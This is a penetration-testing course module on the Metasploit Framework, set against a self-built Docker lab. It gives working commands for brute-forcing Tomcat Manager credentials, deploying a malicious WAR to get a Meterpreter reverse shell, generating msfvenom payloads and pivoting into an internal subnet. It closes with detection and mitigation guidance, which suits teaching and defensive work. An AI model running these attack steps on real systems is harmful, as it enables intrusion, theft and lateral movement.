# The Metasploit Framework

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 16 · Level 200 (OSCP)

> Official description: *Use Metasploit's broad capabilities for exploit development, payload
> generation, and post-exploitation activities to streamline your penetration testing tasks.*

By now you have done every step of an engagement by hand. You enumerated with Nmap (Module 03),
found and fixed a public exploit (Modules 09-10), generated a reverse shell and caught it with a bare
`nc` listener (Modules 08, 11), escalated privileges (Modules 13-14), and pivoted with SSH and
`chisel` (Module 15). Metasploit does none of this *for* you conceptually — it packages the same steps
into one consistent harness so you stop re-typing them. A module is a parametrised, peer-reviewed
version of the exploit you would otherwise hand-port; a *payload* is the shellcode you would otherwise
build with `msfvenom` anyway; `multi/handler` is the same listener you set up with `nc`, but one that
understands staged payloads and Meterpreter; and a *route* is the pivot you set up with `chisel`, run
inside the framework.

That framing matters for the OSCP specifically. The exam **limits** Metasploit — you may use its full
feature set on only one target machine, and `msfvenom` / `multi/handler` are fair game everywhere. So
the goal of this module is not "click the exploit button". It is to understand **what each piece
replaces**, so you can (a) use Metasploit fluently when it is allowed, and (b) reproduce any single
piece by hand the moment it is not. Every technique below is paired with the manual equivalent you
already know.

Everything here runs on a **local Docker range you build**: a Kali attacker, an intentionally weak
Tomcat app server you exploit end to end, and an internal host you can reach only by pivoting through
the first. You never point Metasploit at anything you do not own.

## Learning objectives

By the end of this module you should be able to:

1. **Describe the framework's architecture** — modules (exploit, auxiliary, post, payload, encoder,
   nop), the datastore, the database/workspaces, and sessions — and navigate `msfconsole` fluently
   (`search`, `use`, `info`, `show options`, `set`/`setg`, `run`).
2. **Distinguish payloads from exploits**, and *singles* (stageless) from *staged* payloads, and
   choose the right one for a given situation and firewall posture.
3. **Exploit a service end to end**: enumerate with an auxiliary scanner, select and configure an
   exploit module, obtain a **Meterpreter** session, and manage multiple sessions.
4. **Operate Meterpreter** for post-exploitation — filesystem, `getuid`/`getsystem`, `download`,
   `shell`, `getenv` — and run **post modules** to gather information automatically.
5. **Generate payloads with `msfvenom`** (formats, platforms, encoders, bad-char avoidance) and
   **catch them with `multi/handler`**, matching the handler's payload exactly to the one generated.
6. **Pivot with Metasploit routes** — `autoroute`, `portfwd`, and the SOCKS proxy — to reach a host
   that is only routable through a compromised machine, and explain how this maps to the manual
   tunnelling you learned in Module 15.
7. **Detect and mitigate** Metasploit activity: what Meterpreter, WAR deploys, staged payloads and
   routed scans look like to a defender, and the controls that stop them.

## Background

### What Metasploit is

The Metasploit Framework is an open-source exploitation framework written mostly in Ruby. Think of it
as a library of attack code behind a uniform interface. Instead of hunting down an exploit, reading
its hard-coded target IP, editing the shellcode and compiling it, you load a **module**, `set` a few
named options, and run it. The value is **consistency**: every module exposes the same verbs, every
payload plugs into every compatible exploit, and the one session type (Meterpreter) behaves the same
whether you got it through a web app, an SMB bug or a malicious document.

```
        +-----------------------------------------------------------+
        |                      msfconsole (UI)                      |
        +-----------------------------------------------------------+
        |  Datastore (options: RHOSTS, LHOST, PAYLOAD, ...)         |
        |  Database (PostgreSQL): hosts, services, loot, creds,     |
        |                         workspaces                        |
        +-----------------------------------------------------------+
        |                      Module categories                    |
        |                                                           |
        |  exploit/   auxiliary/   post/   payload/   encoder/  nop/|
        |     |           |          |         |          |      |  |
        |  gains      scan, fuzz,  after a   the code    obfus-  pad|
        |  code exec  brute, DoS   session   that runs   cate       |
        |  (needs a   (no         (gather,   on target   payload    |
        |   payload)   payload)   privesc)   = shellcode            |
        +-----------------------------------------------------------+
                                   |
                                   v
        +-----------------------------------------------------------+
        |        Sessions:  shell  |  meterpreter  (1, 2, 3, ...)   |
        +-----------------------------------------------------------+
```

The module categories you will use most:

- **`exploit/`** — code that abuses a specific vulnerability to run a payload on the target. An exploit
  needs a payload to be useful (the exploit opens the door; the payload is who walks through it).
- **`auxiliary/`** — everything that does *not* carry a payload: port and version scanners, login
  brute-forcers, fuzzers, spoofers, even small servers (SOCKS proxy, capture servers). This is your
  enumeration and credential-attack toolbox inside the framework.
- **`post/`** — modules that run *after* you have a session, through that session: gather credentials,
  dump hashes, enumerate the environment, set up routing, escalate privileges.
- **`payload/`** — the code delivered and run on the target. You rarely `use` these directly; you `set
  PAYLOAD` on an exploit, or generate one standalone with `msfvenom`.
- **`encoder/`** and **`nop/`** — transform or pad a payload (e.g. to dodge bad characters or naive
  signatures). Encoders are *not* reliable AV evasion on their own — see Module 11.

### The datastore and the database

Two different "stores" trip people up:

- The **datastore** is the set of *options* for your current context — `RHOSTS`, `RPORT`, `LHOST`,
  `PAYLOAD`, and so on. `set NAME value` sets an option for the current module; `setg NAME value` sets
  it *globally* so every module inherits it (handy for `LHOST`). `unset` / `unsetg` clear them.
- The **database** is a PostgreSQL instance Metasploit uses to remember your engagement: every host
  and service it sees, loot, cracked creds, and notes, organised into **workspaces** (one per
  engagement). Start it once with `msfdb init` (or `systemctl start postgresql` then `msfdb init`);
  inside the console `db_status` confirms the connection, `workspace -a myjob` creates a workspace,
  and `hosts` / `services` / `creds` query what has been collected. `db_nmap` runs Nmap and files the
  results straight into the database.

### Payloads: singles vs staged, and bind vs reverse

A payload is just shellcode plus a delivery contract. Two axes decide which one to pick.

**Single (stageless) vs staged.** The payload *name* tells you which:

```
  windows/shell_reverse_tcp        <- single: one self-contained blob, no stager
  windows/shell/reverse_tcp        <- staged: a tiny "stage 0" stager + a "stage 1" fetched over the wire
  windows/meterpreter/reverse_tcp  <- staged (the "/" between meterpreter and reverse_tcp is the tell)
```

- A **single** is one complete blob. It is larger but needs no second connection — good when the
  exploit gives you a generous buffer and you want reliability, or when a flaky network would break a
  staged transfer.
- A **staged** payload sends a minimal *stager* first; the stager connects back and downloads the real
  *stage* (e.g. Meterpreter) into memory. It fits in tiny buffers and never touches disk, but it needs
  the handler to serve the stage, so the handler's payload must match **exactly**.

Mnemonic: an underscore (`shell_reverse_tcp`) is a single; a slash (`shell/reverse_tcp`) is staged.

**Bind vs reverse.** A **bind** payload opens a listening port *on the target* and you connect in — it
fails the moment the target is behind NAT or a firewall that blocks inbound. A **reverse** payload
connects *out* from the target back to your `LHOST:LPORT` — this is what you want almost always,
because outbound is usually allowed. In this lab the target can always reach Kali, so we use reverse
payloads throughout.

### Meterpreter

Meterpreter is Metasploit's flagship payload: an in-memory, extensible agent that speaks an encrypted
protocol back to the handler. Compared to a raw shell it gives you file transfer (`upload`/`download`),
a real interactive shell on demand (`shell`), process and token manipulation, pivoting primitives
(`portfwd`, routes), and a stable platform for post modules — all without writing to disk. It is the
payload you pick when Metasploit is allowed and the target platform supports it.

### multi/handler

`exploit/multi/handler` is a standalone listener. It carries no exploit; its only job is to catch a
payload you delivered some other way — a `msfvenom` artefact you ran on the target, a web shell, a
macro. You configure it with the **same** `PAYLOAD`, `LHOST` and `LPORT` you built the artefact with,
run it (often with `-j` to background it as a job), and it receives the session. It is the Metasploit
equivalent of your `nc -lvnp 4444`, upgraded to understand staging and Meterpreter.

## Technique walkthroughs

The commands below mirror the lab exactly (attacker = the `kali` container, first target =
`appserver.lab:8080`). Replace IPs/hostnames with your own lab values; `LHOST` is always your Kali
container's address on the frontend network (`ip -4 addr show eth0`).

### 1. Launching msfconsole and finding a module

```bash
msfdb init          # one-time: start PostgreSQL and create the msf database
msfconsole -q       # -q suppresses the banner
```
```
msf6 > db_status
[*] Connected to msf. Connection type: postgresql.
msf6 > workspace -a pen200-m16      # a fresh workspace for this engagement
```

**Why it works / what it replaces.** The database is optional but turns a pile of scattered notes into
a queryable record. `search` is how you find modules without memorising paths:

```
msf6 > search tomcat_mgr

Matching Modules
================
   #  Name                                             Rank       Description
   -  ----                                             ----       -----------
   0  auxiliary/scanner/http/tomcat_mgr_login          normal     Tomcat Application Manager Login Utility
   1  exploit/multi/http/tomcat_mgr_deploy             excellent  Tomcat Manager Authenticated Deployer ...
   2  exploit/multi/http/tomcat_mgr_upload             excellent  Tomcat Manager Authenticated Upload ...
```

Filter searches with key:value terms — `search type:exploit platform:linux name:tomcat`,
`search cve:2017-5638`, `search rank:excellent`. Read a module before running it:

```
msf6 > info exploit/multi/http/tomcat_mgr_upload
```

`info` shows the options, the targets, the default/compatible payloads, references (CVE, URLs) and the
**rank** (how reliable/safe the module is: `excellent` down to `manual`). Prefer `excellent`/`great`
ranks on engagements; avoid `low`/`manual` ones unless you understand their side effects.

### 2. Enumerating with an auxiliary module

Before exploiting, confirm the service and (here) recover the manager credentials with an auxiliary
scanner — no payload involved:

```
msf6 > use auxiliary/scanner/http/tomcat_mgr_login
msf6 auxiliary(.../tomcat_mgr_login) > set RHOSTS appserver.lab
msf6 auxiliary(.../tomcat_mgr_login) > set RPORT 8080
msf6 auxiliary(.../tomcat_mgr_login) > set USER_FILE /opt/wordlists/users.txt
msf6 auxiliary(.../tomcat_mgr_login) > set PASS_FILE /opt/wordlists/passwords.txt
msf6 auxiliary(.../tomcat_mgr_login) > set STOP_ON_SUCCESS true
msf6 auxiliary(.../tomcat_mgr_login) > run
```
```
[+] appserver.lab:8080 - Login Successful: admin:tomcat
```

**Why it works.** This is Hydra from Module 12, inside the framework: it submits the Manager's Basic
auth with each user/pass pair until one authenticates. `show options` lists everything you can set;
options marked `yes` under *Required* must be filled before `run` will proceed.

### 3. Exploiting to get a Meterpreter session

Load the exploit, set the target and the recovered creds, pick a reverse Meterpreter payload, point it
at Kali, and run:

```
msf6 > use exploit/multi/http/tomcat_mgr_upload
msf6 exploit(.../tomcat_mgr_upload) > set RHOSTS appserver.lab
msf6 exploit(.../tomcat_mgr_upload) > set RPORT 8080
msf6 exploit(.../tomcat_mgr_upload) > set HttpUsername admin
msf6 exploit(.../tomcat_mgr_upload) > set HttpPassword tomcat
msf6 exploit(.../tomcat_mgr_upload) > set payload java/meterpreter/reverse_tcp
msf6 exploit(.../tomcat_mgr_upload) > set LHOST <your-kali-frontend-ip>
msf6 exploit(.../tomcat_mgr_upload) > set LPORT 4444
msf6 exploit(.../tomcat_mgr_upload) > show options   # verify everything required is set
msf6 exploit(.../tomcat_mgr_upload) > run
```
```
[*] Started reverse TCP handler on <kali-ip>:4444
[*] Uploading and deploying ...
[*] Executing ...
[*] Sending stage (...) to appserver
[*] Meterpreter session 1 opened (<kali-ip>:4444 -> <target-ip>:xxxxx)

meterpreter >
```

**Why it works.** The module authenticates to the Manager with your creds, uploads a WAR containing the
Java payload, triggers it (code execution as the Tomcat user), and the staged `java/meterpreter`
connects back to the handler the module started automatically. This is the hand-done "deploy a
malicious WAR" attack, parametrised.

**Sessions.** Background a session with `background` (or Ctrl-Z), list sessions with `sessions -l`, and
return to one with `sessions -i <id>`. `run -j` runs an exploit as a background job so you can keep
working while sessions land.

### 4. Post-exploitation with Meterpreter and post modules

Interactively from the Meterpreter prompt:

```
meterpreter > getuid
Server username: tomcat
meterpreter > sysinfo
meterpreter > pwd
meterpreter > cat /opt/flags/user.txt        # the file flag
meterpreter > download /opt/flags/user.txt    # pull it to your Kali loot dir
meterpreter > getenv PEN200_M16_POST_FLAG      # read one env var
meterpreter > shell                            # drop to a native /bin/sh when you need one
```

Then automate collection with a **post module**. `post/multi/gather/env` dumps the compromised
process's environment through the session:

```
meterpreter > background
msf6 > use post/multi/gather/env
msf6 post(multi/gather/env) > set SESSION 1
msf6 post(multi/gather/env) > run
```
```
[+] PEN200_M16_POST_FLAG=PEN200-M16-POST{env_dump_via_post_module}
...
```

**Why it works.** A post module runs *through* an existing session (`set SESSION <id>`), so it inherits
the access you already have and does the tedious gathering for you. Other staples: `post/linux/gather/
enum_configs`, `post/linux/gather/hashdump`, `post/windows/gather/credentials/*`,
`post/multi/recon/local_exploit_suggester` (suggests privesc exploits for the session). `search type:
post` lists them.

### 5. Generating a payload with msfvenom and catching it with multi/handler

`msfvenom` is Metasploit's standalone payload generator (the merger of the old `msfpayload` +
`msfencode`). It builds the same payloads the console uses, in whatever file format you need:

```bash
# list options
msfvenom --list payloads | grep linux/x64/meterpreter
msfvenom --list formats

# build a staged Linux x64 Meterpreter reverse-TCP ELF
msfvenom -p linux/x64/meterpreter/reverse_tcp \
         LHOST=<kali-ip> LPORT=5555 \
         -f elf -o /tmp/update.elf
```
```
Payload size: ... bytes
Saved as: /tmp/update.elf
```

Key flags: `-p` payload, `-f` output format (`elf`, `exe`, `raw`, `war`, `python`, `psh`, ...), `-o`
output file, `LHOST`/`LPORT` as payload options, `-e <encoder>` and `-i <n>` to encode N iterations,
`-b '\x00...'` to avoid bad characters, `-a`/`--platform` to force arch/platform, `--smallest` to
minimise size. (Encoding is for bad-char avoidance and naive signatures — not real AV evasion; Module
11 covers that.)

Now catch it. The handler's payload must match the artefact's payload **exactly**:

```
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload linux/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST <kali-ip>
msf6 exploit(multi/handler) > set LPORT 5555
msf6 exploit(multi/handler) > run -j         # background the listener as a job
```

Deliver and run `update.elf` on a host you own (in the lab: `upload` it through session 1 and execute
it on the app server). The handler reports a new session:

```
[*] Meterpreter session 2 opened (...)
```

**Why it works / what it replaces.** This is exactly the Module 08/11 pattern — build a reverse shell,
start a listener, run the shell on the target — but the artefact is a Meterpreter payload and the
listener understands staging. If handler and artefact disagree on payload (single vs staged, or a
different stage), you get a dead or immediately-closing session; that mismatch is the single most
common handler bug.

### 6. Pivoting with Metasploit routes

The `internal` host is unreachable from Kali — it lives only on the backend network, behind the app
server. A session on the app server is your route onto that network. This is the SSH/`chisel` pivot of
Module 15, done inside Metasploit.

```
      kali (frontend)                  appserver (frontend + backend)        internal (backend)
      10.x.0.2  ──────────────────────▶  .3 / 172.y.0.2  ──────────────────▶  172.y.0.3
         │   session 1 (meterpreter)         │  autoroute adds 172.y.0.0/24      │  :80 /flag.txt
         │   no route to 172.y.0.0/24        │  through session 1                │
         └───────────── curl via portfwd ────┴───────────────────────────────────┘
```

**Add the route.** Inside the session, `run autoroute -s 172.y.0.0/24` (or the post module
`post/multi/manage/autoroute` with `SESSION` + `SUBNET`) tells the framework to send traffic for that
subnet through session 1. Confirm with `run autoroute -p`. Now Metasploit *modules* (scanners,
exploits) can target `172.y.0.0/24` — but ordinary host tools like `curl` still cannot, because the
route lives inside the framework.

**Scan through the route** with an auxiliary module to find the internal host and port:

```
msf6 > use auxiliary/scanner/portscan/tcp
msf6 > set RHOSTS 172.y.0.3
msf6 > set PORTS 80,443,22
msf6 > run
```

**Reach it from host tools two ways:**

- `portfwd` — forward a single port to your Kali loopback through the session:
  ```
  meterpreter > portfwd add -l 8081 -p 80 -r internal.internal   # or the internal IP
  # then from the kali host prompt:
  curl http://127.0.0.1:8081/flag.txt      ->  PEN200-M16-PIVOT{...}
  ```
- **SOCKS proxy** — expose the whole route to any tool via `proxychains`:
  ```
  msf6 > use auxiliary/server/socks_proxy
  msf6 > set SRVPORT 1080
  msf6 > set VERSION 5
  msf6 > run -j
  # ensure /etc/proxychains4.conf has:  socks5 127.0.0.1 1080
  proxychains curl http://172.y.0.3/flag.txt
  ```

**Why it works.** `autoroute` installs a route in Metasploit's internal router so framework traffic for
the subnet is relayed through the Meterpreter session's socket on the compromised host. `portfwd`
tunnels one TCP port out to your loopback; the SOCKS proxy turns the route into a general-purpose proxy
every socket-aware tool can use. Same idea as `chisel`/SSH `-D`, integrated with your sessions.

## Tools reference

| Tool / command | What it does | Example |
|----------------|--------------|---------|
| `msfconsole -q` | Launch the main console (quiet) | `msfconsole -q -x "db_status"` |
| `msfdb init` | Initialise/start the PostgreSQL database | `msfdb init` |
| `search` | Find modules (filters: `type:` `platform:` `cve:` `rank:`) | `search type:exploit name:tomcat` |
| `use` / `back` | Select / leave a module | `use exploit/multi/http/tomcat_mgr_upload` |
| `info` | Show a module's options, targets, refs, rank | `info <module>` |
| `show options` / `show payloads` | List settable options / compatible payloads | `show options` |
| `set` / `setg` / `unset` | Set an option (locally / globally) | `setg LHOST 10.0.0.2` |
| `run` / `exploit` / `-j` | Execute (optionally as a background job) | `run -j` |
| `sessions -l` / `-i` | List / interact with sessions | `sessions -i 1` |
| `background` | Return a session to the console | `background` |
| Meterpreter core | `getuid sysinfo pwd cat download upload shell getenv ps` | `download /opt/flags/user.txt` |
| `run autoroute` | Add a pivot route through a session | `run autoroute -s 172.20.0.0/24` |
| `portfwd` | Forward a port through a session to loopback | `portfwd add -l 8081 -p 80 -r 172.20.0.3` |
| `auxiliary/server/socks_proxy` | Expose a route as a SOCKS proxy | with `proxychains` |
| `db_nmap` / `hosts` / `services` / `creds` | Scan into / query the database | `db_nmap -sV appserver.lab` |
| `msfvenom` | Generate standalone payloads | `msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=.. LPORT=.. -f elf -o x.elf` |
| `exploit/multi/handler` | Catch a payload delivered out-of-band | `set payload ...; run -j` |

## Common pitfalls

- **Handler/payload mismatch.** The `multi/handler` payload must equal the generated payload *exactly*
  — same stage, same single-vs-staged shape. `shell_reverse_tcp` (single) and `shell/reverse_tcp`
  (staged) are different payloads; mixing them gives a session that never opens or dies instantly.
- **Wrong `LHOST`.** `LHOST` is the address the *target* uses to reach *you*. In a multi-homed/pivoted
  setup that is not always your "main" IP. Set it to the interface the target can actually route to
  (in the lab, Kali's frontend-network IP).
- **Forgetting the route is framework-only.** After `autoroute`, Metasploit modules reach the subnet
  but `curl`/`nmap` on your host do not. Use `portfwd` or the SOCKS proxy + `proxychains` to bring
  host tools onto the route.
- **Leaving `setg` values behind.** Globals set with `setg` leak into the next module and the next
  engagement. `unsetg` / `save` deliberately, and check `show options` after every `use`.
- **Trusting encoders as AV evasion.** `-e x86/shikata_ga_nai -i 10` changes the bytes but modern AV/
  EDR flags the decoder stub and the in-memory payload. Treat encoding as bad-char/signature hygiene,
  not evasion (Module 11).
- **Running everything through Metasploit on the exam.** Full Metasploit is allowed on only one exam
  machine; `msfvenom` and `multi/handler` are unrestricted. Build the habit of reproducing each piece
  by hand so a usage limit never blocks you.
- **Not reading `info`/rank first.** Some modules are DoS-prone or `manual`-rank. Know what a module
  does to a target before you fire it, especially on fragile services.
- **Stale sessions after a target reset.** Rebuilding the lab invalidates open sessions and routes;
  clean up (`sessions -K`, `route flush`) and re-exploit rather than debugging a dead socket.

## Detection and mitigation

**What this attack chain looks like to a defender**

- **Manager brute force (Exercise's auxiliary step):** a burst of HTTP `401`s then a `200`/`403` to
  `/manager/html` from one source, with a `User-Agent` and timing typical of a tool rather than a
  browser. Tomcat's `access_log` and the authentication log record these.
- **WAR deploy / RCE:** a `PUT`/`POST` to `/manager/html/upload` or `/manager/text/deploy`, a new app
  context appearing, and a `.war`/exploded directory written under `webapps/`. The Tomcat process then
  spawns an unexpected child or opens an **outbound** TCP connection — the Meterpreter callback.
- **Staged payload / Meterpreter:** a short initial transfer (the stager) followed by a larger stage
  download over the same egress connection, then long-lived encrypted traffic to an odd port. No file
  touches disk, so disk-based AV may stay silent while network and in-memory telemetry light up.
- **msfvenom artefacts:** default templates and encoder stubs (e.g. `shikata_ga_nai`) are
  well-signatured; a dropped `.elf`/`.exe` that immediately beacons outbound is a strong indicator.
- **Routed scans / pivoting:** scanning or connections to an internal host that *originate from the
  app server* — traffic the app server would never normally generate — appearing on an internal
  segment that has no other reason to see the app server initiate connections.

**Mitigations (for exactly what was attacked)**

- **Lock down the management surface.** Do not expose the Tomcat Manager beyond localhost: keep the
  `RemoteAddrValve` (the lab removed it on purpose), or better, do not deploy the Manager app in
  production at all. Put management behind a VPN/bastion.
- **Kill weak and default credentials.** Strong, unique passwords on `tomcat-users.xml`; remove unused
  roles; enforce lockout/rate-limiting so the brute-force step fails (ties back to Module 12).
- **Least privilege for the service account.** Run Tomcat as an unprivileged user with no shell and a
  read-only app directory so a WAR deploy and any post-exploitation are contained; this blunts the
  flag-read and the pivot.
- **Egress filtering.** Default-deny outbound from servers. A reverse payload and a staged Meterpreter
  both depend on the target dialling out; if the app server cannot open arbitrary outbound TCP, the
  callback never completes.
- **Network segmentation.** The internal host should not be reachable *through* the app server any more
  than it must be. Segment and firewall east-west traffic so a single compromise does not become a
  route onto a trusted subnet; log and alert on app-server-initiated internal connections.
- **Detection engineering.** Alert on Manager auth failures/bursts, new app contexts, server processes
  spawning shells, and servers initiating outbound or lateral connections. EDR with in-memory/behaviour
  detection catches Meterpreter where signature AV does not.

## Key takeaways

- Metasploit does not invent new attacks — it **packages** the manual steps you already know behind one
  consistent interface (modules, datastore, sessions, handler, routes). Learn what each piece replaces.
- Modules split into **exploit / auxiliary / post / payload / encoder / nop**. Exploits need a payload;
  auxiliary carry none; post run through an existing session.
- Payloads are **single (stageless)** or **staged** (underscore vs slash), and **bind** or **reverse**.
  Reverse + staged Meterpreter is the usual pick; the handler must match the payload exactly.
- The core loop: **`search` → `info` → `use` → `set`/`show options` → `run` → session → post modules**.
- **`msfvenom` + `multi/handler`** is the exam-safe, always-available half of the framework: generate a
  payload in the right format, catch it with a matching handler.
- **`autoroute` + `portfwd`/SOCKS** turn a session into a pivot; remember routes are framework-only
  until you forward or proxy them out to host tools.
- Defensively, Metasploit's hallmarks are management-surface abuse, outbound staged callbacks, and
  lateral traffic from a server — all of which least privilege, egress filtering and segmentation blunt.

## Further reading

- Offensive Security / Rapid7, *Metasploit Unleashed* (free): https://www.offsec.com/metasploit-unleashed/
- Rapid7 Metasploit Framework documentation: https://docs.rapid7.com/metasploit/ and
  https://docs.metasploit.com/
- Rapid7, *msfvenom* reference: https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html
- Apache Tomcat Manager "How To" and security notes: https://tomcat.apache.org/tomcat-9.0-doc/manager-howto.html
- MITRE ATT&CK: T1190 Exploit Public-Facing Application; T1059 Command and Scripting Interpreter;
  T1572 Protocol Tunneling; T1090 Proxy; T1021 Remote Services. https://attack.mitre.org/
- CWE-798 Use of Hard-coded/Default Credentials; CWE-306 Missing Authentication for Critical Function.
